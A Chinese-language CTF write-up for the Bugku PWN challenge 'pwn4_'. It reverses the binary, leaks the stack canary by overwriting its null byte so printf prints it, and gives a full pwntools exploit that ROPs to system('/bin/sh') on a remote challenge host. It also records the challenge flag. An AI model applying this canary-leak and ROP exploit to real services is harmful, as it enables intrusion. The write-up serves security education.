# Bugku PWN — `pwn4_` 详细题解

## 一、题目信息

| 项目         | 内容                                                    |
| ------------ | ------------------------------------------------------- |
| **文件名**   | `pwn4_`                                                 |
| **平台**     | Bugku CTF                                               |
| **架构**     | x86-64 (amd64)                                          |
| **保护机制** | Partial RELRO, **Canary found**, NX enabled, **No PIE** |
| **关键函数** | `main`, `hint`                                          |
| **Flag**     | `flag{e270d0006de4411s6d5a73bcd}`                       |

---

## 二、保护机制分析

```
RELRO           STACK CANARY      NX            PIE             RPATH
Partial RELRO   Canary found      NX enabled    No PIE          No RPATH
```

- **Canary found**：存在栈溢出保护，直接覆盖返回地址会触发 `__stack_chk_fail`
- **NX enabled**：栈上不可执行，无法使用 shellcode
- **No PIE**：程序基址固定，IDA 中的地址可直接使用，无需 leak
- **Partial RELRO**：GOT 表部分可写，但本题未用到

---

## 三、逆向分析

### 3.1 `hint` 函数（`0x400803`）

```asm
hint:
    push    rbp
    mov     rbp, rsp
    mov     edi, offset command    ; "echo sixsixsix"
    call    _system
    nop
    pop     rbp
    retn
```

- 直接调用 `system("echo sixsixsix")`
- 说明程序已链接 `system`，且 `.data` 段存在字符串
- **利用价值**：确认 `system@plt` 可用，且程序中存在字符串引用

### 3.2 `main` 函数（`0x400814`）

栈布局：

```
rbp-0x240:  buf[0x240]          ← 第一次 read 的缓冲区
rbp-0x210:  var_210[0x210]      ← 第二次 read 的缓冲区  
rbp-0x008:  canary (8 bytes)    ← 栈保护 cookie
rbp+0x000:  saved rbp (8 bytes)
rbp+0x008:  return address      ← 控制流劫持目标
```

关键汇编逻辑：

```asm
; 第一次交互
lea     rax, [rbp+buf]
mov     edx, 300h       ; nbytes = 768
mov     rsi, rax
mov     edi, 0          ; fd = stdin
call    _read           ; read(0, buf, 0x300)

lea     rax, [rbp+buf]
mov     rsi, rax
mov     edi, offset format   ; "Hello %s\n"
call    _printf         ; printf("Hello %s\n", buf)

; 第二次交互
lea     rax, [rbp+var_210]
mov     edx, 300h       ; nbytes = 768
call    _read           ; read(0, var_210, 0x300)

lea     rax, [rbp+var_210]
mov     rsi, rax
mov     edi, offset aYourMessageIsS   ; "your message is :%s \nBye~"
call    _printf
```

---

## 四、漏洞分析

本题存在 **两处栈溢出** 和 **一处信息泄露**：

| #    | 位置                             | 漏洞类型     | 利用方式                                                     |
| ---- | -------------------------------- | ------------ | ------------------------------------------------------------ |
| 1    | 第一次 `read(0, buf, 0x300)`     | **栈溢出**   | `buf` 大小仅 `0x240`，却读取 `0x300`，溢出 `0xC0` 字节       |
| 2    | `printf("Hello %s\n", buf)`      | **信息泄露** | 覆盖 canary 最低字节 `\x00` 后，`printf` 会继续打印栈上的 canary |
| 3    | 第二次 `read(0, var_210, 0x300)` | **栈溢出**   | `var_210` 大小仅 `0x210`，溢出可覆盖返回地址                 |

### 4.1 为什么能泄露 Canary？

Canary 的设计特点：
- 最低字节固定为 `\x00`，防止被字符串函数意外打印
- 如果人为覆盖这个 `\x00` 为非零值，`printf("%s")` 就会把 canary 的剩余 7 字节当作字符串继续输出

### 4.2 距离计算

| 起点                    | 终点                 | 距离    | 说明           |
| ----------------------- | -------------------- | ------- | -------------- |
| `buf` (`rbp-0x240`)     | `canary` (`rbp-0x8`) | `0x238` | 第一次填充长度 |
| `var_210` (`rbp-0x210`) | `canary` (`rbp-0x8`) | `0x208` | 第二次填充长度 |

---

## 五、利用思路

整体采用 **"泄露 Canary + ROP"** 的两阶段攻击：

### Stage 1：泄露 Canary

1. 发送 `0x238` 个填充字节 + `1` 字节非零值（如 `\x01`）
2. 覆盖 canary 的最低字节 `\x00` → 变为 `\x01`
3. `printf("Hello %s\n", buf)` 打印时，越过 `0x238` 个 `A`，继续输出 canary 的高 7 字节
4. 接收泄露数据，拼接 `\x00` + 高 7 字节 → 完整 canary

### Stage 2：栈溢出 ROP

1. 第二次发送 payload，填充 `0x208` 字节到达 canary
2. 写入正确的 canary → 绕过 `__stack_chk_fail`
3. 覆盖返回地址为 ROP Chain：
   ```
   pop_rdi ; ret
   /bin/sh
   system@plt
   ```

### 所需 Gadget

| Gadget         | 地址       | 来源                   |
| -------------- | ---------- | ---------------------- |
| `pop rdi; ret` | `0x400963` | `__libc_csu_init` 尾部 |
| `system@plt`   | `0x400660` | PLT 表                 |
| `/bin/sh`      | `0x601068` | `.data` 段字符串       |

---

## 六、踩坑与调试记录

### ❌ 第一次失败：`stack smashing detected`

**错误代码：**
```python
canary_high = leak[0x238:0x238+7]   # ❌ 错误！
canary = u64(b'\x00' + canary_high)
```

**错误原因：**
- `leak[0x238]` 是覆盖的 `\x01`，不是 canary 的真实字节
- 这样取到的是 `\x01` + canary 高 6 字节，**丢失了最后一个字节**
- 导致 canary 值错误，触发栈保护

**调试日志：**
```
00000260  41 41 41 41  41 41 41 01  cb 72 ff 1f  03 0b 51 0a
                     ↑ 0x238   ↑ 0x239（canary 真正开始）
```

### ✅ 修正方案

```python
canary = u64(b'\x00' + leak[0x239:0x239+7])   # ✅ 正确
```

- `leak[0x239:0x239+7]` 取到的是 canary 高 7 字节：`cb 72 ff 1f 03 0b 51`
- 完整 canary（小端序）：`0x510b03ff1f72cb00`

---

## 七、完整 Exploit

```python
from pwn import *

context.arch = 'amd64'
context.log_level = 'debug'

# ========== 远程配置 ==========
p = remote('160.202.254.160', 12376)

# ========== 固定地址（No PIE） ==========
pop_rdi     = 0x400963      # pop rdi ; ret
system_plt  = 0x400660      # system@plt
bin_sh      = 0x601068      # "/bin/sh"

# ========== Stage 1: 泄露 Canary ==========
# buf 到 canary 距离 = 0x240 - 0x8 = 0x238
payload1 = b'A' * 0x238 + b'\x01'
p.send(payload1)

p.recvuntil(b'Hello ')
leak = p.recvuntil(b'\n', drop=True)

# 关键：canary 从 leak[0x239] 开始，不是 0x238！
canary = u64(b'\x00' + leak[0x239:0x239+7])
log.success(f"Canary = {hex(canary)}")

# ========== Stage 2: ROP get shell ==========
# var_210 到 canary 距离 = 0x210 - 0x8 = 0x208
payload2 = b'A' * 0x208
payload2 += p64(canary)          # 修复 canary
payload2 += p64(0xdeadbeef)      # fake rbp
payload2 += p64(pop_rdi)         # pop rdi; ret
payload2 += p64(bin_sh)          # rdi = "/bin/sh"
payload2 += p64(system_plt)      # system("/bin/sh")

p.send(payload2)
p.interactive()
```

---

## 八、攻击流程图

```
[发送 payload1: A*0x238 + \x01]
            ↓
[覆盖 canary 最低字节 \x00 → \x01]
            ↓
[printf 打印 canary 高 7 字节]
            ↓
[计算完整 canary]
            ↓
[发送 payload2: A*0x208 + canary + fake_rbp + ROP]
            ↓
[覆盖返回地址 → pop_rdi → /bin/sh → system]
            ↓
[get shell → cat flag]
```

---

## 九、关键知识点总结

| 知识点            | 说明                                                         |
| ----------------- | ------------------------------------------------------------ |
| **Canary 绕过**   | 通过溢出覆盖 canary 的 `\x00` 截断符，配合 `%s` 打印泄露     |
| **索引偏移**      | 泄露 buffer 中，canary 从填充长度+1 的位置开始，不是填充长度处 |
| **ROP 基础**      | x64 下函数参数通过寄存器传递，`system("/bin/sh")` 需要 `rdi` 指向字符串 |
| **No PIE 优势**   | 程序加载基址固定，可直接使用 IDA 中的地址，无需 runtime leak |
| **pwntools 调试** | `context.log_level = 'debug'` 可查看收发字节流，便于定位问题 |

---

## 十、参考命令

```bash
# 查看保护
checksec --file=pwn4_

# 查找 ROP gadget
ROPgadget --binary pwn4_ | grep "pop rdi"

# 查找字符串
strings pwn4_ | grep "/bin/sh"

# 查看段地址
readelf -S pwn4_ | grep .data
```

---

**本题核心**：看似有 Canary 保护无法溢出，实则通过 **"破坏截断符 + 字符串打印"** 的经典组合完成信息泄露，再配合第二次溢出完成 ROP。这种 **"先 leak 再溢出"** 的思路在栈保护绕过中非常常见。